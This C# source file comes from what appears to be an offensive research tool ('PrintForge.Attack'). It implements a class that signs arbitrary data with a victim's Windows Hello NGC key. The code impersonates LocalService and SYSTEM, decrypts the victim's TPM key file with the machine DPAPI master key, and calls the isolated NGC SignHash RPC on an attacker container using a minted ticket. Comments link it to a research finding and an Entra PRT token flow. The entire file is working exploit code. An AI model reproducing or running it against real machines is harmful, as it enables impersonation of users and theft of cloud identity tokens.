using DPAPI;
using PrintForge.Support;
using Shwmae;
using Shwmae.Ngc.Interface.Keys;
using Shwmae.TPM;
using Shwmae.VBS;
using System;
using System.IO;
using System.Linq;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using Tpm2Lib;

namespace PrintForge.Attack {

    //  Exercises a victim NGC key via the released SEK: builds the vtl0 TPM
    //  authorisation blob for the key and drives s_NgcIsoSignHash on the
    //  ATTACKER container ctx, gated on the minted ticket.  Shared by the Entra
    //  PRT flow and the standalone --sign-test.  This is the crux of Finding
    //  E's key-use impact and is audience-agnostic (Entra, MSA, or any key).
    internal sealed class KeySigner {

        readonly RPC.INgcIsoOps _ngc;
        readonly IntPtr _attackerCtx;
        readonly long   _ticketCache, _ticketTx;
        readonly Guid   _victimContainer;

        public KeySigner(RPC.INgcIsoOps ngc, IntPtr attackerCtx,
                         long ticketCache, long ticketTx, Guid victimContainer) {
            _ngc = ngc;
            _attackerCtx = attackerCtx;
            _ticketCache = ticketCache;
            _ticketTx = ticketTx;
            _victimContainer = victimContainer;
        }

        //  cacheTicket covers UnderLock + WhenUnlocked; txTicket covers NoCache
        //  (see DecryptAndCacheSecrets).
        long TicketFor(CacheType c) => c == CacheType.NoCache ? _ticketTx : _ticketCache;

        //  Build the vtl0 TPM blob for a key: resolve its KSP name from the
        //  trustlet, load its PCP key file, decrypt with the machine master
        //  key, and load into the TPM.
        public byte[] BuildVtl0Blob(NgcKeyInfo key) {
            string kspName;
            using (Impersonation.As("LocalService")) {
                var victimCtx = _ngc.OpenContainer(_victimContainer);
                try { kspName = _ngc.GetTpmKspKeyName(victimCtx, key.Vtl1AuthBlob); }
                finally { var h = victimCtx; _ngc.CloseContainer(ref h); }
            }

            using (Impersonation.As("SYSTEM")) {
                var pcpFile = LocatePcpFile(kspName);
                var machineKeys = new MasterKeyProviderLocalMachine();
                var mk = machineKeys.GetMasterKey(pcpFile.TpmKeysBlob.GuidMasterKey)
                    ?? throw new CryptographicException($"No master key {pcpFile.TpmKeysBlob.GuidMasterKey}.");
                var pcpBlob = new PCPBlob(pcpFile.TpmKeysBlob.Decrypt(mk.Key));

                var device = new TbsDevice();
                device.Connect();
                return VBSUtils.GetVtl0Blob(pcpBlob, device, key.IsEcc);
            }
        }

        //  Sign a SHA-256 digest of `data` with the victim key.  For RSA the
        //  trustlet expects the DigestInfo-prefixed hash (hashType=2); the
        //  returned signature is a PKCS#1 v1.5 RSA signature.  For ECDSA the
        //  raw hash is signed and r||s returned.  SignHash is an NgcIso RPC and
        //  runs under LocalService.
        public byte[] SignData(NgcKeyInfo key, byte[] data, byte[] vtl0Blob) {
            var hash = SHA256.HashData(data);
            int hashType = 0;
            byte[] digest = hash;
            if (key.Algorithm == Algorithm.RSA) {
                digest = RsaPkcs1Padding.GetDigestWithPrefix(hash, HashAlgorithmName.SHA256);
                hashType = 2;
            }
            using (Impersonation.As("LocalService"))
                return _ngc.SignHash(_attackerCtx, TicketFor(key.CacheType),
                                     (int)key.KeyType, (int)key.Algorithm, (int)key.CacheType,
                                     key.Vtl1AuthBlob, vtl0Blob, digest, hashType);
        }

        //  Verify a signature produced by SignData against the key's public
        //  cert.  Returns null on success or a reason string on failure.
        public static string Verify(NgcKeyInfo key, byte[] data, byte[] signature) {
            if (key.Cert == null) return "no public cert on key to verify against";
            var hash = SHA256.HashData(data);
            try {
                if (key.Algorithm == Algorithm.RSA) {
                    using var rsa = key.Cert.GetRSAPublicKey();
                    return rsa.VerifyHash(hash, signature, HashAlgorithmName.SHA256, RSASignaturePadding.Pkcs1)
                        ? null : "RSA signature did not verify";
                } else {
                    using var ec = key.Cert.GetECDsaPublicKey();
                    return ec.VerifyHash(hash, signature) ? null : "ECDSA signature did not verify";
                }
            } catch (Exception ex) {
                return "verify threw: " + ex.Message;
            }
        }

        static PCPFile LocatePcpFile(string kspName) {
            var pcpKsp = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.Windows),
                @"ServiceProfiles\LocalService\AppData\Local\Microsoft\Crypto\PCPKSP");
            var fileName = SHA1.HashData(Encoding.Unicode.GetBytes(kspName)).Hex() + ".PCPKEY";
            var hit = Directory.EnumerateFiles(pcpKsp, fileName, SearchOption.AllDirectories).FirstOrDefault()
                ?? throw new FileNotFoundException($"PCP key file {fileName} not found under {pcpKsp}.");
            return new PCPFile(hit);
        }
    }
}
